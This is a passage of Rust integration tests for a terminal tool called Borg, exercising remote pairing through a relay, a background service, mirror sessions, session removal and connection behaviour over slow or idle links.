            Err(error) => {
                ensure!(std::time::Instant::now() < deadline, "the service did not reach the relay: {error:#}")
            }
        }
        service.pump(std::time::Duration::from_millis(100))?;
    };
    loop {
        let reply =
            link_call(&runtime, &mut probe, "mirror_frame", serde_json::json!({"session":"default","after":0}))?;
        let text = reply["text"].as_str().unwrap_or_default().to_owned();
        let ready = (reply["ok"] == true)
            .then(|| serde_json::from_str::<serde_json::Value>(&text).ok())
            .flatten()
            .and_then(|value| {
                value["data"].as_str().and_then(|data| base64::engine::general_purpose::STANDARD.decode(data).ok())
            })
            .is_some_and(|data| String::from_utf8_lossy(&data).contains("notes.txt"));
        if ready {
            break;
        }
        ensure!(std::time::Instant::now() < deadline, "background session did not become ready: {text}");
        service.pump(std::time::Duration::from_millis(100))?;
    }
    let reply = link_call(&runtime, &mut probe, "host_info", serde_json::json!({}))?;
    ensure!(
        reply["ok"] == true
            && serde_json::from_str::<serde_json::Value>(reply["text"].as_str().unwrap_or_default())?["service"]
                == true
    );
    runtime.block_on(async { drop(probe) });
    let client = fixture()?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let target = format!("{name}:Default");
    let mut mirror = Session::builder(BORG, &client)
        .args(&["mirror", &target])
        .size(140, 36)
        .label("service-mirror-client")
        .spawn()?;
    mirror.wait_text("REMOTE MIRROR - CONTROL")?;
    mirror.wait_text("notes.txt")?;
    mirror.send(keys::alt(KeyCode::Char('h')))?;
    mirror.wait_text("This Borg is the host for the selected client.")?;
    mirror.wait_text("Connections: 3")?;
    mirror.send(keys::esc())?;
    mirror.wait_gone("Remote colony")?;
    mirror.send(keys::f(1))?;
    mirror.wait_text("Remote access to this borg")?;
    mirror.send(keys::esc())?;
    mirror.wait_gone("Remote access to this borg")?;
    mirror.send("exit")?.send(keys::enter())?;
    mirror.wait_text("No keeps the current shell running.")?;
    mirror.send(keys::esc())?;
    mirror.wait_gone("No keeps the current shell running.")?;
    mirror.send(keys::ctrl('g'))?;
    ensure!(mirror.wait_exit()?.success());
    Ok(())
}

/// Runs `borg service` with `args` for the fixture's sessions, and what it printed.
fn service_command(fixture: &Fixture, args: &[&str]) -> Result<String> {
    let output =
        std::process::Command::new(BORG).arg("service").args(args).env("BORG_STATE_DIR", fixture.state()).output()?;
    ensure!(output.status.success(), "borg service {args:?}: {}", String::from_utf8_lossy(&output.stderr));
    Ok(String::from_utf8_lossy(&output.stdout).into_owned())
}

/// A Borg in a terminal registers with the background service, which then holds borg cloud for
/// the machine. Pairing goes through the service and is approved in the terminal, and a paired
/// computer's calls reach that terminal's session, counted as an agent there and named in its
/// dialog. The service starts nothing of its own.
#[test]
fn a_borg_in_a_terminal_works_through_the_background_service() -> Result<()> {
    use base64::Engine;
    let relay = relay()?;
    let host = fixture()?;
    host.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let _service =
        Session::builder(BORG, &host).args(&["service", "run"]).size(100, 30).label("member-service").spawn()?;
    let mut terminal = Session::builder(BORG, &host).size(130, 34).label("member-terminal").spawn()?;
    terminal.wait_text(READY)?;
    terminal.wait_until("the terminal's Borg registered with the service", |_| {
        service_command(&host, &["status"])
            .ok()
            .and_then(|status| serde_json::from_str::<serde_json::Value>(&status).ok())
            .is_some_and(|status| {
                status["terminals"] == serde_json::json!(["default"]) && status["sessions"] == serde_json::json!([])
            })
    })?;
    let (computer, _) = pair_computer(&mut terminal, &host)?;
    let claim = fs::read_to_string(host.state().join("link").join("cloud.lock"))?;
    ensure!(
        claim.trim() != terminal.process_id().context("borg's process")?.to_string(),
        "the service holds borg cloud"
    );

    let runtime = tokio::runtime::Builder::new_multi_thread().enable_all().build()?;
    let mut channel = link_channel(&runtime, &computer, r#"{"kind":"session"}"#)?;
    let reply = link_call(&runtime, &mut channel, "host_info", serde_json::json!({}))?;
    let info: serde_json::Value = serde_json::from_str(reply["text"].as_str().unwrap_or_default())?;
    ensure!(info["service"] == true && info["sessions"][0]["terminal"] == true, "{info}");
    let run = serde_json::json!({"tool": "run", "args": {"command": "true"}});
    runtime.block_on(channel.send(&serde_json::to_vec(&run)?))?;
    terminal.wait_text("Remote wants to run")?;
    terminal.wait_text("asked from")?;
    decline(&mut terminal)?;
    terminal.send(keys::down())?;
    terminal.wait_text("◈ Remote")?;
    let declined: serde_json::Value = runtime.block_on(async {
        let bytes =
            tokio::time::timeout(std::time::Duration::from_secs(30), channel.recv()).await??.context("reply")?;
        Ok::<_, anyhow::Error>(serde_json::from_slice(&bytes)?)
    })?;
    ensure!(declined["ok"] == false && declined["text"].as_str().is_some_and(|text| text.contains("declined")));

    let frame =
        link_call(&runtime, &mut channel, "mirror_frame", serde_json::json!({"session": "default", "after": 0}))?;
    let frame: serde_json::Value = serde_json::from_str(frame["text"].as_str().unwrap_or_default())?;
    let data = base64::engine::general_purpose::STANDARD.decode(frame["data"].as_str().unwrap_or_default())?;
    ensure!(String::from_utf8_lossy(&data).contains("notes.txt"), "the mirror shows the terminal's screen");
    runtime.block_on(async { drop(channel) });
    terminal.wait_gone("◈ Remote")?;
    ensure!(!service_command(&host, &["status"])?.contains("\"sessions\":[\""), "nothing runs in the background");
    Ok(())
}

/// The sessions the background service runs, as `borg service status` lists them.
fn background_sessions(fixture: &Fixture) -> Option<serde_json::Value> {
    let status = service_command(fixture, &["status"]).ok()?;
    serde_json::from_str::<serde_json::Value>(&status).ok().map(|status| status["sessions"].clone())
}

/// With `start-service` on, the first Borg starts the background service as the user and
/// registers with it; quitting that Borg leaves the service with no session.
#[test]
fn the_first_borg_starts_the_background_service_and_registers_with_it() -> Result<()> {
    let fixture = fixture()?;
    fixture.configure("return-to-panels = false\nstart-service = true\n")?;
    let terminals = || {
        service_command(&fixture, &["status"])
            .ok()
            .and_then(|status| serde_json::from_str::<serde_json::Value>(&status).ok())
            .map(|status| status["terminals"].clone())
    };
    let mut app = Session::builder(BORG, &fixture).size(120, 34).label("on-demand-service").spawn()?;
    app.wait_text(READY)?;
    app.wait_until("registered with the service it started", |_| terminals() == Some(serde_json::json!(["default"])))?;
    app.send(keys::f(10))?.send("y")?;
    ensure!(app.wait_exit()?.success());
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
    while terminals() != Some(serde_json::json!([])) {
        ensure!(std::time::Instant::now() < deadline, "the service still lists the session");
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    Ok(())
}

/// A service started on demand makes way for one that is installed or run by a supervisor, and
/// the open Borg registers with the new one. A kept service makes way for none.
#[test]
fn a_kept_service_takes_over_from_one_started_on_demand() -> Result<()> {
    let fixture = fixture()?;
    fixture.configure("return-to-panels = false\nstart-service = true\n")?;
    let status = || {
        service_command(&fixture, &["status"])
            .ok()
            .and_then(|status| serde_json::from_str::<serde_json::Value>(&status).ok())
            .map(|status| (status["kept"].clone(), status["terminals"].clone()))
    };
    let registered = |kept: bool| Some((serde_json::json!(kept), serde_json::json!(["default"])));
    let mut app = Session::builder(BORG, &fixture).size(120, 34).label("hand-over-terminal").spawn()?;
    app.wait_text(READY)?;
    app.wait_until("registered with the service it started", |_| status() == registered(false))?;
    let _kept = Session::builder(BORG, &fixture).args(&["service", "run"]).label("hand-over-kept").spawn()?;
    app.wait_until("registered with the kept service", |_| status() == registered(true))?;
    let refused = second_kept_service(&fixture)?;
    let said = String::from_utf8_lossy(&refused.stderr);
    ensure!(!refused.status.success() && said.contains("already running"), "a second kept service gives up: {said}");
    ensure!(status() == registered(true), "the kept service runs on");
    Ok(())
}

/// Runs `borg service run` beside a kept service and returns what it said as it gave up. A pipe
/// keeps those words after it exits, where a terminal may lose them.
fn second_kept_service(fixture: &Fixture) -> Result<std::process::Output> {
    const GIVE_UP_WAIT: std::time::Duration = std::time::Duration::from_secs(10);
    const POLL: std::time::Duration = std::time::Duration::from_millis(50);
    let mut service = std::process::Command::new(BORG)
        .args(["service", "run"])
        .env("HOME", fixture.home())
        .env("BORG_CONFIG_DIR", fixture.config())
        .env("XDG_RUNTIME_DIR", fixture.runtime())
        .env("BORG_STATE_DIR", fixture.state())
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()?;
    let deadline = std::time::Instant::now() + GIVE_UP_WAIT;
    while service.try_wait()?.is_none() {
        if std::time::Instant::now() >= deadline {
            service.kill()?;
            anyhow::bail!("a second kept service ran on");
        }
        std::thread::sleep(POLL);
    }
    Ok(service.wait_with_output()?)
}

/// `borg service attach` keeps a session running in the background and shows it here. Ctrl-]
/// leaves it running; quitting Borg in it ends it, and the service stops keeping it.
#[test]
fn detaching_keeps_a_background_session_and_quitting_borg_in_it_ends_it() -> Result<()> {
    const DRAWN: &str = "F10Quit";
    let fixture = fixture()?;
    let mut service =
        Session::builder(BORG, &fixture).args(&["service", "run"]).label("background-quit-service").spawn()?;
    service.wait_until("the service answers", |_| background_sessions(&fixture).is_some())?;
    let attach = |label| {
        Session::builder(BORG, &fixture).args(&["service", "attach", "Default"]).size(120, 34).label(label).spawn()
    };
    let mut attached = attach("background-quit-detach")?;
    attached.wait_text(DRAWN)?;
    attached.send(keys::ctrl(']'))?;
    ensure!(attached.wait_exit()?.success(), "Ctrl-] detaches");
    ensure!(background_sessions(&fixture) == Some(serde_json::json!(["default"])), "the session keeps running");
    let mut attached = attach("background-quit-again")?;
    attached.wait_text(DRAWN)?;
    attached.send(keys::f(10))?.send("y")?;
    service.wait_until("the session ended", |_| background_sessions(&fixture) == Some(serde_json::json!([])))?;
    attached.wait_exit()?;
    let registry: serde_json::Value = serde_json::from_slice(&fs::read(fixture.state().join("sessions.json"))?)?;
    ensure!(registry[0]["background"] == false, "{registry}");
    Ok(())
}

#[test]
fn remote_sessions_can_be_removed_from_colony_without_deleting_host_files() -> Result<()> {
    for background in [false, true] {
        let relay = relay()?;
        let host = fixture()?;
        host.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
        let mut broker = Session::builder(BORG, &host).size(130, 34).label("remove-session-broker").spawn()?;
        broker.wait_text(READY)?;
        let (computer, machine) = pair_computer(&mut broker, &host)?;
        for name in ["Throwaway", "Keep"] {
            let output = std::process::Command::new(BORG)
                .args(["sessions", "create", name])
                .env("BORG_STATE_DIR", host.state())
                .output()?;
            ensure!(output.status.success(), "{}", String::from_utf8_lossy(&output.stderr));
        }
        let registry: serde_json::Value = serde_json::from_slice(&fs::read(host.state().join("sessions.json"))?)?;
        let entries = registry.as_array().context("session registry")?;
        let id = entries
            .iter()
            .find(|entry| entry["name"] == "Throwaway")
            .and_then(|entry| entry["id"].as_str())
            .context("Throwaway ID")?;
        let keep = entries
            .iter()
            .find(|entry| entry["name"] == "Keep")
            .and_then(|entry| entry["id"].as_str())
            .context("Keep ID")?;
        let workspace = host.state().join("sessions").join(id);
        let kept_workspace = host.state().join("sessions").join(keep);
        fs::create_dir_all(&workspace)?;
        fs::create_dir_all(&kept_workspace)?;
        fs::write(workspace.join("saved-proof"), b"saved workspace")?;
        fs::write(kept_workspace.join("saved-proof"), b"keep workspace")?;
        fs::write(host.home().join("keep-machine-file"), b"keep machine file")?;
        let mut target = if background {
            broker.send(keys::f(10))?.send("y")?;
            ensure!(broker.wait_exit()?.success());
            drop(broker);
            service_command(&host, &["keep", "Throwaway"])?;
            Session::builder(BORG, &host)
                .args(&["service", "run"])
                .size(130, 34)
                .label("remove-session-service")
                .spawn()?
        } else {
            Session::builder(BORG, &host)
                .args(&["--session", id])
                .size(130, 34)
                .label("remove-session-target")
                .spawn()?
        };
        if !background {
            target.wait_text(READY)?;
        }
        let client = fixture()?;
        client
            .configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n[plugins]\nagent-cloud = false\n"))?;
        fs::create_dir_all(client.state().join("link"))?;
        for file in COMPUTER_FILES {
            fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
        }
        let mut local = Session::builder(BORG, &client).size(150, 36).label("remove-session-client").spawn()?;
        local.wait_text(READY)?;
        local.wait_until("target session holds its running lock", |_| {
            fs::OpenOptions::new()
                .read(true)
                .write(true)
                .open(workspace.join(".lock"))
                .is_ok_and(|file| file.try_lock().is_err())
        })?;
        local.send(keys::alt(KeyCode::Char('h')))?;
        local.wait_text(&format!("Host {machine} · Throwaway"))?;
        local.send(keys::down())?.send(keys::enter())?;
        local.wait_text(&format!("Host {machine}:Throwaway"))?;
        local.send(keys::ctrl('o'))?;
        local.wait_text(&format!("Host {machine}:Throwaway console"))?;
        local.send("printf 'remote console' > \"$HOME/remove-console-proof\"")?.send(keys::enter())?;
        local
            .wait_until("target remote console is connected", |_| host.home().join("remove-console-proof").exists())?;
        local.wait_until("remote console prompt ready", |screen| {
            screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "$")
        })?;
        local.send(keys::ctrl('o'))?.send(keys::alt(KeyCode::Char('h')))?;
        local.wait_text(&format!("Host {machine} · Throwaway"))?;
        local.send(keys::down())?.send(keys::f(8))?;
        local.wait_text("Remove remote session")?;
        local.wait_text("Files on the machine are kept.")?;
        local.send(keys::enter())?;
        local.wait_gone("Remove remote session")?;
        ensure!(workspace.exists(), "No keeps the session and its saved workspace");
        local.send(keys::f(8))?;
        local.wait_text("Remove remote session")?;
        local.send("y")?;
        local.wait_gone(&format!("Host {machine} · Throwaway"))?;
        local.wait_text(&format!("Host {machine} · Keep"))?;
        local.wait_until("saved workspace removed after the session exits", |_| !workspace.exists())?;
        ensure!(fs::read(kept_workspace.join("saved-proof"))? == b"keep workspace");
        ensure!(fs::read(host.home().join("keep-machine-file"))? == b"keep machine file");
        if !background {
            ensure!(target.wait_exit()?.success());
        }
        local.wait_text("Remote session removed.")?;
        local.wait_gone("Checking paired hosts…")?;
        local.send(keys::key(KeyCode::Home))?;
        local.wait_until("Default session is selected after removal", |screen| {
            highlighted(screen, &format!("Host {machine} · Default"))
        })?;
        local.send(keys::f(8))?;
        local.wait_text("Default session is protected")?;
        local.send(keys::esc())?;
        local.wait_gone("Remote colony")?;
        local.send(keys::ctrl('o'))?;
        local.wait_text("Borg console")?;
        local.send("printf 'local console' > \"$HOME/remove-local-proof\"")?.send(keys::enter())?;
        local.wait_until("client console restored after removal", |_| {
            client.home().join("remove-local-proof").exists()
        })?;
        ensure!(!host.home().join("remove-local-proof").exists());
        if background {
            let until = std::time::Instant::now() + std::time::Duration::from_secs(5);
            while std::time::Instant::now() < until {
                local.pump(std::time::Duration::from_millis(100))?;
                ensure!(!workspace.exists(), "the service must not recreate a removed session");
            }
        }
    }
    Ok(())
}

#[test]
fn host_colony_shows_paired_clients_and_updates_connection_counts() -> Result<()> {
    use std::os::unix::fs::PermissionsExt;
    let relay = relay()?;
    let host = fixture()?;
    host.configure(&format!("relay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(BORG, &host).size(140, 36).label("colony-clients-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    let paired: serde_json::Value = serde_json::from_slice(&fs::read(host.state().join("link/computers.json"))?)?;
    let client_name = paired[0]["name"].as_str().context("paired client name")?;
    let target = format!("{name}:Default");
    let client = fixture()?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let mut mirror = Session::builder(BORG, &client)
        .args(&["mirror", &target])
        .size(140, 36)
        .label("colony-clients-viewer")
        .spawn()?;
    mirror.wait_text("REMOTE MIRROR - CONTROL")?;
    mirror.wait_text("notes.txt")?;
    remote.send(keys::alt(KeyCode::Char('h')))?;
    remote.wait_text(&format!("Client {client_name} · Connected"))?;
    let screen = remote.wait_text("Connections: 3")?;
    ensure!(screen.lines().iter().filter(|line| line.contains(&format!("Client {client_name}"))).count() == 1);
    ensure!(!screen.contains("This Borg: client"));
    ensure!(fs::metadata(host.state().join("link/clients.sock"))?.permissions().mode() & 0o777 == 0o600);
    remote.send(keys::tab())?;
    remote.wait_text("No paired hosts")?;
    remote.send(keys::tab())?;
    remote.wait_text(&format!("Client {client_name} · Connected"))?;
    mirror.send(keys::ctrl('g'))?;
    ensure!(mirror.wait_exit()?.success());
    remote.wait_text(&format!("Client {client_name} · Not connected"))?;
    remote.wait_text("Connections: 0")?;
    remote.send(keys::esc())?;
    remote.wait_gone("Remote colony")?;
    Ok(())
}

#[test]
fn remote_mirror_connection_can_be_cancelled_times_out_and_retries() -> Result<()> {
    use std::sync::atomic::Ordering;
    let (relay, paused) = relay_with_connection_gate()?;
    let host = fixture()?;
    host.configure(&format!("relay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(BORG, &host).size(130, 34).label("stalled-mirror-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    let client = fixture()?;
    client.configure(&format!("relay = \"{relay}\"\n[plugins]\nagent-cloud = false\n"))?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let mut local = Session::builder(BORG, &client).size(140, 34).label("stalled-mirror-client").spawn()?;
    local.wait_text(READY)?;
    local.send(keys::alt(KeyCode::Char('h')))?;
    local.wait_text(&format!("Host {name} · Default"))?;
    paused.paused.store(true, Ordering::SeqCst);
    local.send("m")?;
    let first = local.wait_text(&format!("Connecting mirror to {name}:Default"))?;
    local.wait_text("Esc: cancel connection")?;
    local.wait_until("the connection spinner keeps animating", |screen| {
        screen.text() != first.text() && screen.contains("Connecting mirror to")
    })?;
    let cancelled = std::time::Instant::now();
    local.send(keys::esc())?;
    local.wait_gone("Connecting mirror to")?;
    ensure!(cancelled.elapsed() < std::time::Duration::from_secs(2), "Esc must cancel promptly");
    local.wait_text(&format!("Host {name} · Default"))?;
    local.send("m")?;
    local.wait_text("Connecting mirror to")?;
    // The connection gives up after 10 seconds, as long as a wait lasts, so the wait starts later.
    local.pump(std::time::Duration::from_secs(5))?;
    local.wait_text("Connection timed out after 10 seconds")?;
    local.wait_text("while opening remote connections")?;
    local.wait_text("M: retry mirror")?;
    local.wait_gone("Esc: cancel connection")?;
    paused.paused.store(false, Ordering::SeqCst);
    remote.send(keys::f(1))?;
    remote.wait_text("Remote access to this borg")?;
    remote.send(keys::esc())?;
    remote.wait_gone("Remote access to this borg")?;
    local.send("m")?;
    local.wait_text("REMOTE MIRROR - CONTROL")?;
    local.wait_text("notes.txt")?;
    local.send(keys::ctrl('g'))?;
    local.wait_text("F1Help")?;
    local.send(keys::f(1))?;
    local.wait_text("Remote access to this borg")?;
    Ok(())
}

#[test]
fn a_single_worker_host_serves_large_native_mirror_frames_and_keeps_responding() -> Result<()> {
    let relay_url = relay()?;
    let host = fixture()?;
    host.configure(&format!("relay = \"{relay_url}\"\n"))?;
    host.executable(
        "single-worker-borg",
        &format!("#!/bin/sh\nTOKIO_WORKER_THREADS=1 exec '{}' \"$@\"\n", BORG.replace('\'', "'\\''")),
    )?;
    let binary = host.work().join("single-worker-borg");
    let mut remote =
        Session::builder(&binary, &host).size(195, 62).truecolor(true).label("single-worker-host").spawn()?;
    remote.wait_text("5 items")?;
    let (computer, _) = pair_computer(&mut remote, &host)?;
    remote.send(keys::esc())?;
    remote.wait_gone("Remote access to this borg")?;
    let servers: serde_json::Value = serde_json::from_slice(&fs::read(computer.join("link/servers.json"))?)?;
    let server = &servers[0];
    let relay = borg_link::Relay::parse(server["relay"].as_str().unwrap()).context("test relay")?;
    let key = borg_link::unhex(server["key"].as_str().unwrap()).context("server key")?;
    let identity = computer_identity(&computer)?;
    let runtime = tokio::runtime::Builder::new_multi_thread().enable_all().build()?;
    runtime.block_on(async {
        let socket = borg_link::relay::dial(&relay, &key).await?;
        let mut channel = borg_link::initiate(socket, &identity, &key, br#"{"kind":"session"}"#, borg_link::Exchange::PostQuantum).await?;
        channel.recv().await?.context("host hello")?;
        for (cols, rows) in [(1, 1), (20, 5), (150, 60)] {
            let request = serde_json::json!({"tool":"mirror_frame","args":{"session":"default","after":0,"wait_ms":0,"cols":cols,"rows":rows}});
            channel.send(&serde_json::to_vec(&request)?).await?;
            let response = tokio::time::timeout(std::time::Duration::from_secs(5), channel.recv()).await??;
            let reply: serde_json::Value = serde_json::from_slice(&response.context("mirror frame")?)?;
            ensure!(reply["ok"] == true, "{reply}");
            let frame: serde_json::Value = serde_json::from_str(reply["text"].as_str().context("frame JSON")?)?;
            ensure!(frame["data"].as_str().is_some_and(|data| !data.is_empty()));
        }
        Ok::<_, anyhow::Error>(())
    })?;
    remote.send(keys::f(1))?;
    remote.wait_text("Remote access to this borg")?;
    Ok(())
}

#[test]
fn mirror_opens_all_channels_on_a_slow_connection_before_taking_control() -> Result<()> {
    use std::sync::atomic::Ordering;
    let (relay, gate) = relay_with_connection_gate()?;
    let host = fixture()?;
    host.configure(&format!("relay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(BORG, &host).size(130, 34).label("slow-mirror-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    let client = fixture()?;
    client.configure(&format!("relay = \"{relay}\"\n[plugins]\nagent-cloud = false\n"))?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let mut local = Session::builder(BORG, &client).size(140, 34).label("slow-mirror-client").spawn()?;
    local.wait_text(READY)?;
    local.send(keys::alt(KeyCode::Char('h')))?;
    local.wait_text(&format!("Host {name} · Default"))?;
    gate.delay_ms.store(2200, Ordering::SeqCst);
    let started = std::time::Instant::now();
    local.send("m")?;
    local.wait_text("Connecting mirror to")?;
    local.wait_text("REMOTE MIRROR - CONTROL")?;
    ensure!(started.elapsed() < std::time::Duration::from_secs(12), "channels must open concurrently");
    local.wait_text("notes.txt")?;
    local.send(keys::f(1))?;
    local.wait_text("Remote access to this borg")?;
    remote.wait_text("Remote access to this borg")?;
    local.send(keys::esc())?;
    local.wait_gone("Remote access to this borg")?;
    local.send(keys::ctrl('g'))?;
    local.wait_until("local panels after the slow mirror", |screen| {
        screen.contains("F1Help") && !screen.contains("REMOTE MIRROR")
    })?;
    Ok(())
}

#[test]
fn a_mirror_in_a_shorter_window_shows_the_whole_host_and_the_host_gets_its_rows_back() -> Result<()> {
    const HOST: (u16, u16) = (130, 34);
    const CLIENT: (u16, u16) = (140, 34);
    const BANNER_ROWS: usize = 2;
    let last_drawn = |screen: &Snapshot| screen.lines().iter().rposition(|line| !line.trim().is_empty());
    let relay = relay()?;
    let host = fixture()?;
    host.configure(&format!("relay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(BORG, &host).size(HOST.0, HOST.1).label("fitted-mirror-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    remote.send(keys::esc())?;
    remote.wait_gone("Remote access to this borg")?;
    let client = fixture()?;
    client.configure(&format!("relay = \"{relay}\"\n[plugins]\nagent-cloud = false\n"))?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let mut local = Session::builder(BORG, &client).size(CLIENT.0, CLIENT.1).label("fitted-mirror-client").spawn()?;
    local.wait_text(READY)?;
    local.send(keys::alt(KeyCode::Char('h')))?;
    local.wait_text(&format!("Host {name} · Default"))?;
    local.send("m")?;
    local.wait_text("REMOTE MIRROR - CONTROL")?;
    let shown = usize::from(CLIENT.1) - BANNER_ROWS;
    let fitted = remote.wait_until("the host laid out for the mirror's window", |screen| {
        last_drawn(screen) == Some(shown - 1) && screen.contains("has control")
    })?;
    local.wait_until("every row the host draws, above the banner", |screen| {
        screen.lines()[..shown] == fitted.lines()[..shown]
    })?;
    local.send(keys::ctrl('g'))?;
    local.wait_until("local panels after the mirror", |screen| {
        screen.contains("F1Help") && !screen.contains("REMOTE MIRROR")
    })?;
    remote
        .wait_until("the host's whole terminal again", |screen| last_drawn(screen) == Some(usize::from(HOST.1) - 1))?;
    Ok(())
}

#[test]
fn remote_console_echo_stays_responsive_over_a_delayed_link() -> Result<()> {
    use std::sync::atomic::Ordering;
    let binary = std::env::var_os("BORG_LATENCY_BINARY").map_or_else(|| Path::new(BORG).to_path_buf(), Into::into);
    let (relay, gate) = relay_with_connection_gate()?;
    let host = fixture()?;
    host.configure(&format!("relay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(&binary, &host).size(130, 34).label("latency-console-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    let client = fixture()?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    gate.transit_ms.store(25, Ordering::SeqCst);
    let target = format!("{name}:Default");
    let mut local = Session::builder(&binary, &client)
        .args(&["--remote", &target])
        .size(150, 34)
        .label("latency-console-client")
        .spawn()?;
    local.wait_text(&format!("Host {name}:Default"))?;
    local.send(keys::ctrl('o'))?;
    local.wait_text(&format!("Host {name}:Default console"))?;
    local.wait_until("remote prompt", |screen| {
        screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "$")
    })?;
    let mut typed = String::new();
    for key in "abcdefghijkl".chars() {
        typed.push(key);
        let expected = format!("$ {typed}");
        let started = std::time::Instant::now();
        local.send(key.to_string())?;
        local.wait_until("remote echo", |screen| {
            screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == expected)
        })?;
        let elapsed = started.elapsed();
        ensure!(elapsed < std::time::Duration::from_millis(750), "remote echo took {elapsed:?}");
    }
    local.send(keys::ctrl('u'))?;
    local.send(keys::ctrl('o'))?;
    local.wait_text(&format!("Host {name}:Default"))?;
    Ok(())
}

#[test]
fn native_mirror_delivers_keys_and_frames_over_a_delayed_link() -> Result<()> {
    use std::sync::atomic::Ordering;
    let binary = std::env::var_os("BORG_LATENCY_BINARY").map_or_else(|| Path::new(BORG).to_path_buf(), Into::into);
    let (relay, gate) = relay_with_connection_gate()?;
    let host = fixture()?;
    host.configure(&format!("relay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(&binary, &host).size(195, 62).label("latency-mirror-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    let client = fixture()?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    gate.transit_ms.store(25, Ordering::SeqCst);
    let target = format!("{name}:Default");
    let mut mirror = Session::builder(&binary, &client)
        .args(&["mirror", &target])
        .size(195, 64)
        .label("latency-mirror-client")
        .spawn()?;
    mirror.wait_text("REMOTE MIRROR - CONTROL")?;
    mirror.wait_text("notes.txt")?;
    for _ in 0..4 {
        let started = std::time::Instant::now();
        mirror.send(keys::f(1))?;
        mirror.wait_text("Remote access to this borg")?;
        let elapsed = started.elapsed();
        ensure!(elapsed < std::time::Duration::from_millis(750), "input-to-screen took {elapsed:?}");
        mirror.send(keys::esc())?;
        mirror.wait_gone("Remote access to this borg")?;
    }
    let mut typed = String::new();
    for key in "abcdefghijkl".chars() {
        typed.push(key);
        let suffix = format!(" {typed}");
        let started = std::time::Instant::now();
        mirror.send(key.to_string())?;
        mirror.wait_until("mirrored typing", |screen| {
            screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim_end().ends_with(&suffix))
        })?;
        let elapsed = started.elapsed();
        ensure!(elapsed < std::time::Duration::from_millis(750), "mirrored echo took {elapsed:?}");
    }
    mirror.send(keys::ctrl('u'))?;
    mirror.send(keys::ctrl('g'))?;
    ensure!(mirror.wait_exit()?.success());
    remote.send(keys::f(1))?;
    remote.wait_text("Remote access to this borg")?;
    Ok(())
}

#[test]
fn mirror_keeps_connections_alive_while_quiet_and_while_typing() -> Result<()> {
    let relay = relay_with_idle_proxy(std::time::Duration::from_secs(25))?;
    let host = fixture()?;
    host.configure(&format!("relay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(BORG, &host).size(130, 34).label("idle-mirror-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    let client = fixture()?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let target = format!("{name}:Default");
    let mut mirror =
        Session::builder(BORG, &client).args(&["mirror", &target]).size(140, 36).label("idle-mirror-client").spawn()?;
    mirror.wait_text("REMOTE MIRROR - CONTROL")?;
    mirror.wait_text("notes.txt")?;
    let until = std::time::Instant::now() + std::time::Duration::from_secs(50);
    while std::time::Instant::now() < until {
        mirror.pump(std::time::Duration::from_millis(100))?;
        ensure!(mirror.snapshot().contains("REMOTE MIRROR - CONTROL"), "the quiet mirror stays connected");
    }
    ensure!(!remote.snapshot().contains("Remote access to this borg"), "keepalives do not send host keys");
    let until = std::time::Instant::now() + std::time::Duration::from_secs(30);
    while std::time::Instant::now() < until {
        mirror.send(keys::f(1))?;
        mirror.wait_text("Remote access to this borg")?;
        mirror.send(keys::esc())?;
        mirror.wait_gone("Remote access to this borg")?;
        mirror.pump(std::time::Duration::from_millis(500))?;
        ensure!(mirror.snapshot().contains("REMOTE MIRROR - CONTROL"), "the active mirror stays connected");
    }
    mirror.send(keys::ctrl('t'))?;
    mirror.send(keys::f(1))?;
    mirror.wait_text("Remote access to this borg")?;
    remote.wait_text("Remote access to this borg")?;
    mirror.send(keys::esc())?;
    mirror.wait_gone("Remote access to this borg")?;
    mirror.send(keys::ctrl('g'))?;
    ensure!(mirror.wait_exit()?.success());
